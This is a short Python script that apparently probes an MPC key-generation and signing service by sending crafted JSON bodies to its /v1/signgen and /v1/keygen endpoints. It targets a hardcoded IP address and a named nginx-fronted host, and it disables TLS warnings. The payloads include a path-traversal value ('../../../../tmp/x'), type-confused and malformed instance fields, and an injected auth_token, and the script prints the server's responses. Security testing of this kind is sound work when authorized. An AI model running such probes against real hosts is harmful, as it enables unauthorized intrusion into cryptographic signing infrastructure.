import requests,json
requests.packages.urllib3.disable_warnings()
S=requests.Session()
base="http://64.23.136.3:8081"; nginx="https://mpc.surge.dev"
bodies=[
 {},
 {"instance":"aa"*32},
 {"instance":"aa"*32,"opts":{}},
 {"instance":"aa"*32,"opts":{"instance":"aa"*32,"setup":{"auth_token":"x"}},"signing_key":"x","ttl":10},
 {"instance":"../../../../tmp/x","opts":{},"signing_key":"x","ttl":10},
 {"instance":123,"opts":{}},
 {"instance":"zz"*32,"opts":{},"signing_key":"x","ttl":10},
]
for path in ["/v1/signgen","/v1/keygen"]:
    for b in bodies:
        try:
            r=S.post(base+path,json=b,timeout=8)
            print("direct",path,json.dumps(b)[:60],"=>",r.status_code,len(r.content),r.text[:200].replace("\n"," "))
        except Exception as e: print("direct",path,"ERR",type(e).__name__,str(e)[:60])
# nginx path
for b in bodies[:4]:
    try:
        r=S.post(nginx+"/party-0/v1/signgen",json=b,timeout=8)
        print("nginx",json.dumps(b)[:60],"=>",r.status_code,len(r.content),r.text[:200].replace("\n"," "))
    except Exception as e: print("nginx ERR",type(e).__name__,str(e)[:60])
